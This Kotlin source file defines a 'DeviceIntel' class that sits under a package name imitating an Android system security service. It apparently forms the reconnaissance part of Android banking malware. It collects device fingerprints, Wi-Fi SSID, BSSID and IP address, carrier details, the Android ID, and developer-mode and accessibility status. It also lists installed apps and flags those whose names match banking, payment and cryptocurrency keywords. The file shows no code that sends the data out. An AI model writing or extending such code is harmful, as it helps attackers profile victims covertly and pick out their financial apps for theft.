package com.android.security.services.system

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.location.Address
import android.location.Geocoder
import android.location.LocationManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.wifi.WifiManager
import android.os.Build
import android.os.Environment
import android.os.StatFs
import android.os.BatteryManager
import android.provider.Settings
import android.telephony.TelephonyManager
import androidx.core.content.ContextCompat
import java.net.InetAddress
import java.net.NetworkInterface
import java.util.Locale

class DeviceIntel(private val context: Context) {
    fun collect(): Map<String, String> {
        val intel = mutableMapOf<String, String>()
        collectHardware(intel)
        collectOS(intel)
        collectDisplay(intel)
        collectMemory(intel)
        collectStorage(intel)
        collectBattery(intel)
        collectNetwork(intel)
        collectWifi(intel)
        collectCarrier(intel)
        collectLocale(intel)
        collectSettings(intel)
        collectInstalledApps(intel)
        return intel
    }

    private fun collectHardware(intel: MutableMap<String, String>) {
        intel["device.manufacturer"] = Build.MANUFACTURER
        intel["device.model"] = Build.MODEL
        intel["device.brand"] = Build.BRAND
        intel["device.product"] = Build.PRODUCT
        intel["device.hardware"] = Build.HARDWARE
        intel["device.board"] = Build.BOARD
        intel["device.fingerprint"] = Build.FINGERPRINT
        intel["device.abis"] = if (Build.VERSION.SDK_INT >= 21) Build.SUPPORTED_ABIS.joinToString(",") else "unknown"
    }

    private fun collectOS(intel: MutableMap<String, String>) {
        intel["os.version"] = Build.VERSION.RELEASE
        intel["os.sdk"] = Build.VERSION.SDK_INT.toString()
        intel["os.codename"] = Build.VERSION.CODENAME
        intel["os.security_patch"] = if (Build.VERSION.SDK_INT >= 23) Build.VERSION.SECURITY_PATCH else "unknown"
        intel["os.build_id"] = Build.ID
        intel["os.build_display"] = Build.DISPLAY
    }

    private fun collectDisplay(intel: MutableMap<String, String>) {
        try {
            val display = context.resources.displayMetrics
            intel["display.resolution"] = "${display.widthPixels}x${display.heightPixels}"
            intel["display.density_dpi"] = display.densityDpi.toString()
            intel["display.density"] = display.density.toString()
            val xInches = display.widthPixels.toFloat() / display.xdpi
            val yInches = display.heightPixels.toFloat() / display.ydpi
            intel["display.size_inches"] = String.format(Locale.US, "%.1f", kotlin.math.sqrt((xInches * xInches + yInches * yInches).toDouble()))
        } catch (_: Exception) {}
    }

    private fun collectMemory(intel: MutableMap<String, String>) {
        try {
            val mi = java.io.File("/proc/meminfo").readText()
            val totalMatch = Regex("MemTotal:\\s+(\\d+)").find(mi)
            if (totalMatch != null) {
                intel["memory.total_mb"] = (totalMatch.groupValues[1].toLong() / 1024).toString()
            }
            val availMatch = Regex("MemAvailable:\\s+(\\d+)").find(mi)
            if (availMatch != null) {
                intel["memory.available_mb"] = (availMatch.groupValues[1].toLong() / 1024).toString()
            }
        } catch (_: Exception) {}
    }

    private fun collectStorage(intel: MutableMap<String, String>) {
        try {
            val path = Environment.getDataDirectory()
            val stat = StatFs(path.path)
            val blockSize = stat.blockSizeLong
            val totalBlocks = stat.blockCountLong
            val freeBlocks = stat.availableBlocksLong
            intel["storage.total_gb"] = String.format(Locale.US, "%.1f", (totalBlocks * blockSize) / 1_073_741_824.0)
            intel["storage.free_gb"] = String.format(Locale.US, "%.1f", (freeBlocks * blockSize) / 1_073_741_824.0)
        } catch (_: Exception) {}
    }

    private fun collectBattery(intel: MutableMap<String, String>) {
        try {
            val bm = context.getSystemService(Context.BATTERY_SERVICE) as? BatteryManager
            if (bm != null) {
                intel["battery.level"] = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY).toString()
                val plugged = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_STATUS)
                intel["battery.charging"] = (plugged == BatteryManager.BATTERY_STATUS_CHARGING || plugged == BatteryManager.BATTERY_STATUS_FULL).toString()
            }
        } catch (_: Exception) {}
    }

    private fun collectNetwork(intel: MutableMap<String, String>) {
        try {
            val cm = context.getSystemService(Context.CONNECTIVITY_SERVICE) as? ConnectivityManager
            val nc = cm?.activeNetwork?.let { cm.getNetworkCapabilities(it) }
            if (nc != null) {
                intel["network.connected"] = "true"
                intel["network.wifi"] = nc.hasTransport(NetworkCapabilities.TRANSPORT_WIFI).toString()
                intel["network.cellular"] = nc.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR).toString()
                intel["network.vpn"] = nc.hasTransport(NetworkCapabilities.TRANSPORT_VPN).toString()
            } else {
                intel["network.connected"] = "false"
            }
        } catch (_: Exception) {}
    }

    private fun collectWifi(intel: MutableMap<String, String>) {
        if (!hasPermission(Manifest.permission.ACCESS_WIFI_STATE)) return
        try {
            val wm = context.getSystemService(Context.WIFI_SERVICE) as? WifiManager ?: return
            val info = wm.connectionInfo ?: return
            intel["wifi.ssid"] = info.ssid?.removeSurrounding("\"") ?: ""
            intel["wifi.bssid"] = info.bssid ?: ""
            intel["wifi.rssi"] = info.rssi.toString()
            intel["wifi.link_speed"] = "${info.linkSpeed} Mbps"
            intel["wifi.frequency"] = "${info.frequency} MHz"
            val ip = info.ipAddress
            intel["wifi.ip_address"] = String.format(Locale.US, "%d.%d.%d.%d", ip and 0xFF, ip shr 8 and 0xFF, ip shr 16 and 0xFF, ip shr 24 and 0xFF)
        } catch (_: Exception) {}
    }

    private fun collectCarrier(intel: MutableMap<String, String>) {
        if (!hasPermission(Manifest.permission.READ_PHONE_STATE)) return
        try {
            val tm = context.getSystemService(Context.TELEPHONY_SERVICE) as? TelephonyManager ?: return
            intel["carrier.name"] = tm.networkOperatorName ?: ""
            intel["carrier.operator"] = tm.networkOperator ?: ""
            intel["carrier.country_iso"] = tm.networkCountryIso ?: ""
            val simOp = tm.simOperatorName ?: ""
            intel["carrier.sim_operator"] = simOp
            val nt = tm.dataNetworkType
            intel["carrier.network_type"] = when (nt) {
                TelephonyManager.NETWORK_TYPE_LTE -> "LTE"
                TelephonyManager.NETWORK_TYPE_NR -> "5G"
                TelephonyManager.NETWORK_TYPE_HSPAP -> "HSPA+"
                else -> nt.toString()
            }
        } catch (_: Exception) {}
    }

    private fun collectLocale(intel: MutableMap<String, String>) {
        val locale = context.resources.configuration.locales[0] ?: Locale.getDefault()
        intel["locale.language"] = locale.language
        intel["locale.country"] = locale.country
        intel["locale.display"] = locale.displayName
        intel["timezone.id"] = java.util.TimeZone.getDefault().id
        intel["timezone.offset"] = (java.util.TimeZone.getDefault().rawOffset / 1000 / 60).toString()
    }

    private fun collectSettings(intel: MutableMap<String, String>) {
        try {
            intel["settings.android_id"] = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID) ?: ""
            intel["settings.developer_mode"] = (Settings.Secure.getInt(context.contentResolver, Settings.Global.DEVELOPMENT_SETTINGS_ENABLED, 0) == 1).toString()
            intel["settings.accessibility"] = (Settings.Secure.getInt(context.contentResolver, Settings.Secure.ACCESSIBILITY_ENABLED, 0) == 1).toString()
        } catch (_: Exception) {}
    }

    private fun collectInstalledApps(intel: MutableMap<String, String>) {
        try {
            val pm = context.packageManager
            val apps = pm.getInstalledApplications(PackageManager.GET_META_DATA)
            intel["apps.total_installed"] = apps.size.toString()
            val flagged = mutableListOf<String>()
            val bankKeywords = listOf("bank", "pay", "fintech", "credit", "finance", "wallet", "crypto", "bitcoin", "coinbase", "binance")
            for (app in apps) {
                val pkg = app.packageName
                for (kw in bankKeywords) {
                    if (pkg.contains(kw, ignoreCase = true)) {
                        flagged.add(pkg)
                        break
                    }
                }
            }
            intel["apps.flagged_count"] = flagged.size.toString()
            flagged.take(10).forEachIndexed { i, pkg ->
                intel["apps.flagged_$i"] = pkg
            }
        } catch (_: Exception) {}
    }

    private fun hasPermission(perm: String): Boolean {
        return ContextCompat.checkSelfPermission(context, perm) == PackageManager.PERMISSION_GRANTED
    }
}
